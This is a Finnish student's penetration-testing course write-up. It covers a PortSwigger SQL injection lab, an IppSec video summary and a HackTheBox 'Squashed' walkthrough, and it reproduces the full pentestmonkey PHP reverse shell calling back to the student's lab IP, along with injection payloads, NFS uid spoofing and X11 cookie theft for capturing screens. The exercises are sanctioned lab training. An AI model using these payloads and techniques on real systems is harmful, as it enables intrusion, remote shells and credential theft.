Tehtävänanto on Tero Karvisen [Penetration testing](https://terokarvinen.com/2023/tunkeutumistestaus-2023-kevat/) kurssilta. Lähdin tekemään tehtäviä 17.4 pidettyjen oppituntien pohjalta. Kaikki tehtävät on tehty virtuaalikoneella, Kali Linuxilla.

![2023-04-18_14-54](https://user-images.githubusercontent.com/112076418/232769353-716e981c-d903-4e3f-bdb6-af80887f9b07.png)



### x) Katso ja tiivistä (Tässä x-alakohdassa ei tarvitse tehdä testejä tietokoneella, vain lukeminen tai kuunteleminen ja tiivistelmä riittää. Tiivistämiseen riittää muutama ranskalainen viiva.)
- Yksi valitsemasi [IppSec:n murtautumisvideo](https://www.youtube.com/@ippsec).

Katsoin videon [HackTheBox - Shoppy](https://youtu.be/AJc53DUdt1M). Valitsin kyseisen videon siksi, että Shoppy ei ole vaikeusasteeltaa kovin vaikea ja se vaikutti helposti ymmärrettävältä. Videosta tehtyjen muistiinpanojen avulla voisin itse kokeilla murtaa kyseisen koneen jossain vaiheessa.

Avainkohtia videossa:
- Error viestin avulla pättely, että kyseessä on NodeJS applikaatio (Cannot GET /)
- Koska applikaation on perustuu [NodeJS:ään](https://www.simplilearn.com/tutorials/nodejs-tutorial/what-is-nodejs), niin IpSec päättelee, että äppi käyttää mongoDB tietokantaa, eikä mySQL tietokantaa. 
- BurpSuitella payloadin tekeminen JSON muodossa, ei toiminut
- noSQL boolean injektion suoritus jolla pääsi sisälle, `admin '||'1'=='1`
- Käyttäjien tiedot sai ladattua samalla injektiolla hakupalkin kautta 
- [crackstationin](https://crackstation.net/) avulla salasanahashien murtaminen
- Mattermost subdomainin löytö [Fuff](https://github.com/ffuf/ffuf) työkalulla, jonne löydetyt kirjautumistiedot sopivat.

```
ffuf -u http://shoppy.htb -H "Host: FUZZ.shoppy.htb" - w /opt/SecLists/Discovery/DNS/bitquark-subdomains-top100000.txt
```
- subdomainista jaegerin käyttäjätietojen löytäminen keskustelukanavan kautta ja niiden käyttäminen ssh yhteyden muodostamiseksi
- password managerin murtaminen, yritys cräshätä buffer overflown avulla, ei onnistunut
- [strings](https://www.howtogeek.com/427805/how-to-use-the-strings-command-on-linux/) työkalun avulla salasana password manageriin, josta talteen sai deploy käyttäjän salasanan.
```
strings -e -l password-manager
sudo -u deploy /home/deploy/password-manager
```
- ssh yhteys deploy käyttäjälle, josta alkoi käyttöoikeuksien laajentaminen
- käyttöoikeuksien laajentaminen onnistui [kontin](https://andrecamillo.medium.com/cyber-security-engineer-fundamentals-docker-and-containers-86dc2f63893b) avulla joka mountataan juureen.
```
docker run --rm -it -v /:/mnt alpine /bin/sh
```
- Bonuksena password managerin binaryn tutkiminen [Ghidra](https://github.com/NationalSecurityAgency/ghidra) työkalulla

### a) We like to shop. Ratkaise Portswigger Academyn ["Lab: SQL injection vulnerability in WHERE clause allowing retrieval of hidden data"](https://portswigger.net/web-security/sql-injection/lab-retrieve-hidden-data). (Tee tarvittaessa tunnus Portswigger Academyyn).

Aloitin tehtävän ensin menemällä sivulle https://portswigger.net/web-security/sql-injection/lab-retrieve-hidden-data ja luomalla sinne käyttäjän. Tehtävänä oli suorittaa SQL injektio, jonka seurauksena näkyville tulostuisi tiedot kaikista tuotteista, mukaan lukien ne, joita ei ole vielä julkaistu. Kategoriaa valittaessa applikaatio käyttää seuraavaa SQL lauseketta:
```
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```

![2023-04-18_15-50](https://user-images.githubusercontent.com/112076418/232783661-8e451055-ed03-4a9a-a76f-fad4dbc9db1b.png)

Kun avasin labraharjoituksen, niin näkymä oli seuraavanlainen:

![2023-04-18_11-26](https://user-images.githubusercontent.com/112076418/232768389-08ad3c30-cd83-4d2f-b8dd-dace6db38ec6.png)

Sivua tutkimalla ei löytynyt minkäänlaista hakukenttää, mihin syöttää injektiota. Palasin takaisin edellisen viikon tehtävän [PortSwigger](https://portswigger.net/web-security/sql-injection) SQL injection artikkeliin ja löysin sieltä apua tehtävään. Injektion voi syöttää suoraan selaimen hakupalkkiin ositteen perään alla olevan kuvan mukaisesti.

![2023-04-18_13-21](https://user-images.githubusercontent.com/112076418/232768564-fc6d6462-ea8b-4019-9789-706cde47aa21.png)

Painoin Corporate gifts linkistä, joka vei minut uudelle sivulle. Lisäsin injektion ohjeen mukaisesti category osion loppuun.

![2023-04-18_14-48](https://user-images.githubusercontent.com/112076418/232768575-e08fc2da-c6de-40f3-9ff7-8faffd662537.png)

Injektiona toimii `'+OR+1=1--`, jossa `'` sulkee kyselyn ja `1 = 1` antaa arvoksi TOSI. `+` merkit korvaavat välilyönnit selaimen kentässä. `--` kommentoi ulos kokonaan 'released' kohan, jolloin lauseke toimii seuraavasti:
```
SELECT * FROM products WHERE category = 'Corporate gifts' OR 1 = 1 --
```
1 = 1 on TOSI, joten lauseke tulostaa kaikki tuotteet kaikista kategorioista riippumatta siitä onko tuote julkaistu vai ei.

![2023-04-18_13-22](https://user-images.githubusercontent.com/112076418/232768601-ff3a87e6-d1f4-428c-9da9-a45b2444b9e9.png)

Harjoitus ratkaistu! Kaikenkaikkiaan näkyvällä olevia tuotteita oli 12 kappaletta, mutta injektion avulla näkyviin tuli 8 lisää, eli yhteensä 20 tuotetta!

### f) Vapaaehtoinen tai vaihtoehtotehtävä kohdille b-e: korkkaa yksi normaali kone HackTheBoxin Machines-kohdasta.
```
b) HTB. Tee HackTheBox.com tunnus. Avaa OpenVPN-yhteys "Starting Point" verkkoon. Estä tunnelin ulkopuolinen liikenne eli liikenne oikeaan Internettiin (vinkit alla). Testaa, että normaali Internet-liikenteesi on estetty.

c) Meow. Käynnistä "Starting point": "Meow". (Spawn machine). Tallenna ruutukaappaus sivusta, jossa näkyy koneen osoite ja tunkeutumistehtäviä. Porttiskannaa kone ja analysoi tulokset. Suorita HTB:n antamat tehtävät. Raportoi normaalisti, "Starting point" -koneista saa julkaista läpikävelyohjeita.

d) Fawn. Ratkaise Fawn. (HTB Starting point)

e) Dancing. Ratkaise Dancing. (HTB Starting point)
```

Lyhyt VPN asennusohje muistiin:

1. Lataa starting_point VPN HTB sivulta

![2023-04-19_15-01](https://user-images.githubusercontent.com/112076418/233784815-03ded987-3056-4f7c-8a68-cd3b223a9493.png)

2. Verkkoasetuksista VPN Connections > Configure VPN...

![2023-04-19_13-19](https://user-images.githubusercontent.com/112076418/233784816-6a8669c7-527a-495a-9c1b-70650c60b609.png)

3. "+" nappi aukaisee uuden valikon, josta voidaa määrittää yhteyden tyyppi

![2023-04-22_15-26](https://user-images.githubusercontent.com/112076418/233784887-eb951320-08d5-43f8-b477-212f5c6dfeb0.png)

4. Valinnaksi Import a saved VPN configuration, jonne liitetään ladattu tiedosto

![2023-04-22_15-26_1](https://user-images.githubusercontent.com/112076418/233784828-3c1e074f-7799-4184-8728-47526fe6702c.png)

ip a komennolla nähdään uusi yhteys tun0, joka on asennettu VPN yhteys. Sitten vielä tarkistus, että muu yhteys on estetty

![2023-04-22_15-40](https://user-images.githubusercontent.com/112076418/233785270-c4234b6b-ac62-4270-bf90-37c3f3796734.png)

Google ei vastaa, mutta kone HTB verkossa vastasi, eli tulos on haluttu.
***


Olin aikaisemmin jo tehnyt koneet Meow Fawn ja Dancing, joten Korvasin ylläolevat tehtävät kurssikaverin [Sickin](https://github.com/therealhalonen) suosittelemalla, helpoksi luokitellulla Squashed nimisellä koneella. Kone löytyy Retired välilehdeltä.

![2023-04-19_13-02](https://user-images.githubusercontent.com/112076418/233142115-318b76c6-377b-4ba8-bf90-4c7beb1c9617.png)

![2023-04-19_13-07](https://user-images.githubusercontent.com/112076418/233141919-f6507051-cca8-4bbc-9bb8-b5a6de9b7841.png)

![htbSquashed](https://user-images.githubusercontent.com/112076418/233141634-a9f1f9f3-aa8c-4e07-8422-30f0d5a83c52.png)

Tämä oli minun ensimmäinen "normaali" HTB kone, joten käytin apuna HackTheBoxin sivulta ladattavaa Squashed Walkthrough ohjetta aina silloin, kun tuntui, että olin eksyksissä. 

![2023-04-24_13-37](https://user-images.githubusercontent.com/112076418/233972750-06bbb2fd-50a0-43fa-b8ba-abf8843cad9e.png)


Aloitin skannaamalla osoitteen 10.10.11.191 portit ja niiden palvelut versionumeroineen.

![kuva](https://user-images.githubusercontent.com/112076418/233142406-48a8d4b1-679a-45e0-a511-734d42918468.png)

Osoitteesta löytyi neljä avointa porttia, jotka olivat 22 SSH, 80 HTTP, 111 RPCBIND ja 2049 NFS. Koneen kuvauksessa luki, että Squashed harjoituskoneessa on kyse väärin konfiguroidusta NFS (Network File Share) palvelusta, joka mahdollistaa esiintymisen toisena käyttäjänä. Tämän tiedon innoittamana lähdin tutkimaan https://resources.infosecinstitute.com/topic/exploiting-nfs-share/ artikkelia, jossa näytetään miten NFS haavoittuvuutta voidaan hyödyntää.

HTTP 80 portti viittasi siihen, että koneella saattaisi olla nettisivu. Ennenkuin lähdin työstämään ja etsimään haavoittuvuutta NFS palvelusta, niin kävin vielä koneen osoitteessa 10.10.11.191 katsomassa olisiko siellä jotain mitä voisi hyödyntää. 

![2023-04-24_13-44](https://user-images.githubusercontent.com/112076418/233974123-0f46d001-e4d6-4e6f-8e3f-6c8a81e03f9b.png)

Sivulla ei näyttänyt nopeasti katsottuna olevan mitään näkyviä linkkejä tai kenttiä joita olisi voinut hyödyntää, joten siirryin eteenpäin tutkimaan potentiaalista NFS haavoittuvuutta.

Annoin komennon `sudo showmount -e 10.10.11.191`, joka näytti tiedostopolut, jotka olivat jaettuina ja mountattavissa.

![kuva](https://user-images.githubusercontent.com/112076418/233142746-e6da0e0b-ee6a-4205-8d90-39cb43ae47d6.png)

Osoitteesta löytyi kaksi tiedostopolkua. Tein molemmille omat kansiot, jonka jälkeen mounttasin ne omiin kansioihinsa.

![kuva](https://user-images.githubusercontent.com/112076418/233149930-3d4d8cab-a9f5-4ddf-acb9-033c2f9a8df3.png)

![kuva](https://user-images.githubusercontent.com/112076418/233149952-b2edb6ba-91e6-4231-bd49-a6f4de9e4985.png)

Yritin katsoin mitä kaikkea kansiot pitivät sisällään, mutta sain ilmoituksen Permission denied wwwdata/ kansiolta. Tiedostojen nimistä päättelin, että kyseinen kansio sisältää osoitteen websivut. Tämä voisi olla hyvä paikka lisätä sivulle reverse shelli ja ajaa se selaimesta.
Reverse shell on toiminto/koodinpätkä, jonka avulla kohteena oleva kone ottaa minuun yhteyden, ja sitä kautta pääsen käsiksi kohteen komentoriville.

![kuva](https://user-images.githubusercontent.com/112076418/233150042-2fa74337-97a3-4842-a479-935e7cd7b743.png)

Katsoin tarkemmin kansion käyttöoikeudet, jotta nään kuka sitä voi lukea ja kuka voi sinne kirjoittaa.

![kuva](https://user-images.githubusercontent.com/112076418/233277021-98fe8eeb-b7f8-4ce2-9693-df14e28feef5.png)

Kansion omistaja on käyttäjä, jonka userid on 2017, joten loin uuden käyttäjän nimeltä pikkupoika ja lisäsin sille käyttäjä id:ksi 2017.

![2023-04-20_13-00](https://user-images.githubusercontent.com/112076418/233333222-c225c5f7-8388-4b4f-a8c5-b8be5d01f251.png)


Tämän jälkeen vaihdon käyttäjälle pikkupoika ja menin tutkimaan kansiota. Pääsin kansioon ja kokeilin ensin tehdä tyhjän tiedoston. Kun tämä onnistui, niin latasin [Pentestmonkey.netistä](https://pentestmonkey.net/tools/web-shells/php-reverse-shell) php-reverse-shellin ja lisäsin sen tekemääni tiedostoon. Laitoin IP osoitteeksi oman osoitteeni 10.10.14.47, sekä portiksi 9001. Sivustolla oli läpikävelyohjeet reverse shellin tekemiseen ja sen käyttämiseen.

![2023-04-20_13-04](https://user-images.githubusercontent.com/112076418/233333803-05648174-619f-4a9a-99a1-66f652103355.png)

shelli.php:n sisältö:
```
<?php
// php-reverse-shell - A Reverse Shell implementation in PHP
// Copyright (C) 2007 pentestmonkey@pentestmonkey.net
//
// This tool may be used for legal purposes only.  Users take full responsibility
// for any actions performed using this tool.  The author accepts no liability
// for damage caused by this tool.  If these terms are not acceptable to you, then
// do not use this tool.
//
// In all other respects the GPL version 2 applies:
//
// This program is free software; you can redistribute it and/or modify
// it under the terms of the GNU General Public License version 2 as
// published by the Free Software Foundation.
//
// This program is distributed in the hope that it will be useful,
// but WITHOUT ANY WARRANTY; without even the implied warranty of
// MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
// GNU General Public License for more details.
//
// You should have received a copy of the GNU General Public License along
// with this program; if not, write to the Free Software Foundation, Inc.,
// 51 Franklin Street, Fifth Floor, Boston, MA 02110-1301 USA.
//
// This tool may be used for legal purposes only.  Users take full responsibility
// for any actions performed using this tool.  If these terms are not acceptable to
// you, then do not use this tool.
//
// You are encouraged to send comments, improvements or suggestions to
// me at pentestmonkey@pentestmonkey.net
//
// Description
// -----------
// This script will make an outbound TCP connection to a hardcoded IP and port.
// The recipient will be given a shell running as the current user (apache normally).
//
// Limitations
// -----------
// proc_open and stream_set_blocking require PHP version 4.3+, or 5+
// Use of stream_select() on file descriptors returned by proc_open() will fail and return FALSE under Windows.
// Some compile-time options are needed for daemonisation (like pcntl, posix).  These are rarely available.
//
// Usage
// -----
// See http://pentestmonkey.net/tools/php-reverse-shell if you get stuck.

set_time_limit (0);
$VERSION = "1.0";
$ip = '10.10.14.47';  // CHANGE THIS
$port = 9001;       // CHANGE THIS
$chunk_size = 1400;
$write_a = null;
$error_a = null;
$shell = 'uname -a; w; id; /bin/sh -i';
$daemon = 0;
$debug = 0;

//
// Daemonise ourself if possible to avoid zombies later
//

// pcntl_fork is hardly ever available, but will allow us to daemonise
// our php process and avoid zombies.  Worth a try...
if (function_exists('pcntl_fork')) {
	// Fork and have the parent process exit
	$pid = pcntl_fork();
	
	if ($pid == -1) {
		printit("ERROR: Can't fork");
		exit(1);
	}
	
	if ($pid) {
		exit(0);  // Parent exits
	}

	// Make the current process a session leader
	// Will only succeed if we forked
	if (posix_setsid() == -1) {
		printit("Error: Can't setsid()");
		exit(1);
	}

	$daemon = 1;
} else {
	printit("WARNING: Failed to daemonise.  This is quite common and not fatal.");
}

// Change to a safe directory
chdir("/");

// Remove any umask we inherited
umask(0);

//
// Do the reverse shell...
//

// Open reverse connection
$sock = fsockopen($ip, $port, $errno, $errstr, 30);
if (!$sock) {
	printit("$errstr ($errno)");
	exit(1);
}

// Spawn shell process
$descriptorspec = array(
   0 => array("pipe", "r"),  // stdin is a pipe that the child will read from
   1 => array("pipe", "w"),  // stdout is a pipe that the child will write to
   2 => array("pipe", "w")   // stderr is a pipe that the child will write to
);

$process = proc_open($shell, $descriptorspec, $pipes);

if (!is_resource($process)) {
	printit("ERROR: Can't spawn shell");
	exit(1);
}

// Set everything to non-blocking
// Reason: Occsionally reads will block, even though stream_select tells us they won't
stream_set_blocking($pipes[0], 0);
stream_set_blocking($pipes[1], 0);
stream_set_blocking($pipes[2], 0);
stream_set_blocking($sock, 0);

printit("Successfully opened reverse shell to $ip:$port");

while (1) {
	// Check for end of TCP connection
	if (feof($sock)) {
		printit("ERROR: Shell connection terminated");
		break;
	}

	// Check for end of STDOUT
	if (feof($pipes[1])) {
		printit("ERROR: Shell process terminated");
		break;
	}

	// Wait until a command is end down $sock, or some
	// command output is available on STDOUT or STDERR
	$read_a = array($sock, $pipes[1], $pipes[2]);
	$num_changed_sockets = stream_select($read_a, $write_a, $error_a, null);

	// If we can read from the TCP socket, send
	// data to process's STDIN
	if (in_array($sock, $read_a)) {
		if ($debug) printit("SOCK READ");
		$input = fread($sock, $chunk_size);
		if ($debug) printit("SOCK: $input");
		fwrite($pipes[0], $input);
	}

	// If we can read from the process's STDOUT
	// send data down tcp connection
	if (in_array($pipes[1], $read_a)) {
		if ($debug) printit("STDOUT READ");
		$input = fread($pipes[1], $chunk_size);
		if ($debug) printit("STDOUT: $input");
		fwrite($sock, $input);
	}

	// If we can read from the process's STDERR
	// send data down tcp connection
	if (in_array($pipes[2], $read_a)) {
		if ($debug) printit("STDERR READ");
		$input = fread($pipes[2], $chunk_size);
		if ($debug) printit("STDERR: $input");
		fwrite($sock, $input);
	}
}

fclose($sock);
fclose($pipes[0]);
fclose($pipes[1]);
fclose($pipes[2]);
proc_close($process);

// Like print, but does nothing if we've daemonised ourself
// (I can't figure out how to redirect STDOUT like a proper daemon)
function printit ($string) {
	if (!$daemon) {
		print "$string\n";
	}
}

?> 

```

Sitten laitoin netcatin kuuntelemaan porttia 9001 komennolla: `nc -nlvp 9001`. Parametrien selitykset netcatin man sivujen mukaan:
```
-n           numeric-only IP addresses, no DNS
-l           listen mode, for inbound connects
-v           verbose [use twice to be more verbose]
-p port      local port number (port numbers can be individual or ranges: lo-hi [inclusive])

```

![kuva](https://user-images.githubusercontent.com/112076418/233160973-51632404-13fb-4b5c-ae5a-b8231bcbdf70.png)

Sen jälkeen kokeilin syöttää selaimeen koneen IP osoitteen ja lisätä tekemäni tiedoston sivun osoitteen perään ajaakseni sen.

```
http://10.10.11.191/shelli.php
```

![kuva](https://user-images.githubusercontent.com/112076418/233159877-9aea6a24-c66d-4b49-ab21-75daa7fe48d7.png)

Terminaliin avautui miltei välittömästi yhteys! Pääsin käyttäjälle Alex

![kuva](https://user-images.githubusercontent.com/112076418/233161025-c27101f2-9def-4dc8-b9f0-ebe2f4220afe.png)

Syöttämällä komentoriville `python3 -c 'import pty;pty.spawn("/bin/bash")'` sain käyttööni käyttäjäystävällisemmän shellin. (Kiitos [Sicki](https://github.com/therealhalonen))

Navigoin Alexin kotihakemistoon ja löysin sieltä user.txt tiedoston, josta löytyi ensimmäinen lippu.

![2023-04-19_21-02](https://user-images.githubusercontent.com/112076418/233165800-9c02d2af-5cb3-4dd1-ab96-6937bda678ee.png)

User owned!

![2023-04-19_21-03](https://user-images.githubusercontent.com/112076418/233162040-b33417bc-d404-412b-8854-16960fe5d7b1.png)

Root flägin saaminen oli paljon hankalampi homma, joten jouduin käyttämään Squashed läpikävelyohjetta aika lailla alusta loppuu. Ratkaisu löytyi jo aiemmin mountatusta /home/ross kansiosta. Tarkoitus oli lukea näyttöpalvelinjärjestelmä X11 .Xauthority tiedoston keksi ja käyttää sitä, jotta voisin esiintyä Rossina ja ottaa kuvakaappauksia Rossin työpöydältä.

![kuva](https://user-images.githubusercontent.com/112076418/233334604-07d564fc-dc43-405a-b0f8-24bdc2aeb0c5.png)

Lukeakseni .Xauthority tiedoston, piti minun ensin luoda käyttäjä, jonka uid on 1001. 

![2023-04-20_13-12](https://user-images.githubusercontent.com/112076418/233335870-6855547d-00df-4c04-a7b2-31db0070cc34.png)

Tämän jälkeen luin tiedoston ja kopioin keksin base64 muodossa.

![2023-04-20_12-26](https://user-images.githubusercontent.com/112076418/233334831-792122a3-87c5-499b-a14f-e53ce177ba9a.png)

Menin takaisin Alex käyttäjälle ja kopioin saamani keksin polkuun /tmp/.Xauthority komennolla `echo <base64 koodattu keksi> | base64 -d > /tmp/.Xauthority`. Tämän jälkeen annoin komennon `export XAUTHORITY=/tmp/.Xauthority`, jolloin sain oikeudet ottaa kuvakaappauksia Rossin sessiosta. 

![2023-04-20_12-28](https://user-images.githubusercontent.com/112076418/233334837-1f709672-30ba-488e-9fd6-d64f3b40e8e7.png)

Kuvien ottamiseen oli läpikävelydokumentissa selkeät ohjeet ja selitykset.

`xwd -root -screen -silent -display :0 > /tmp/screen.xwd` komento ottaa kuvan näytöltä :0, joka tässä tapauksessa kuuluu Rossille ja lisää sen /tmp kansioon.

![2023-04-19_20-59 - Copy](https://user-images.githubusercontent.com/112076418/233343309-91cbc4be-81fe-4b23-9dd8-be62a5695f5f.png)


```
-root: select root window
-screen: send GetImage request to root window
-silent: operate silently
-display: specify server to connect to
```

![2023-04-20_12-28_1](https://user-images.githubusercontent.com/112076418/233334838-3c38d495-1af2-4068-8067-e9921523f500.png)

Nyt kun kuva oli otettu, niin piti pystyttää python http server /tmp kansioon, jotta otetun kuvakaappauksen pystyisi sieltä lataamaan. Tämä onnistui komennolla:
```
python3 -m http.server
```
![2023-04-20_14-09](https://user-images.githubusercontent.com/112076418/233348826-59ad84ac-61d4-471f-96c1-dffda49f885e.png)

Kun serveri oli pystyssä, kokeilin ladata kuvan palvelimenlta wgetin avulla Kalille.

![2023-04-20_12-23](https://user-images.githubusercontent.com/112076418/233334841-8e721364-d52c-479c-8504-2ef5870ca0e7.png)

Sain kuvan ladattua. ImageMagickin convert työkalulla pystyi muuttamaan tiedoston sellaiseen muotoon, jota pystyi katsella.

![2023-04-20_12-24](https://user-images.githubusercontent.com/112076418/233334842-6b77246c-1ef1-4160-b1dc-41da8e50fad7.png)

Kuvakaappauksesta paljastui näkymä KeePassXC password managerista, josta selvisi käyttäjänimi root ja sen salasana

![2023-04-20_12-25](https://user-images.githubusercontent.com/112076418/233334847-c2bdfdff-2f5e-45b5-85dc-2e1b060333b3.png)

Kokeilin vaihtaa käyttäjäksi root ja syöttää saamani salasanan kohdekoneella. Tämän jälkeen metsästin flägiä, joka löytyi rootin kotihakemistosta.

![2023-04-20_12-43](https://user-images.githubusercontent.com/112076418/233334851-dad0ade1-0a52-4bab-8f57-58b8cc75f61b.png)

Root flägin syötettyäni sain ilmoituksen:

![2023-04-20_12-44](https://user-images.githubusercontent.com/112076418/233334855-732d94b2-8a92-4e6e-a919-10886d563a18.png)

Vaikka kone oli luokiteltu helpoksi, niin silti se oli itselleni hieman haastava ja paljon aikaavievä, sillä se sisälsi paljon uusia menetelmiä, joista en ollut ennen kuullut, kuten kuvakaappauksen ottaminen etänä keksin avulla. 
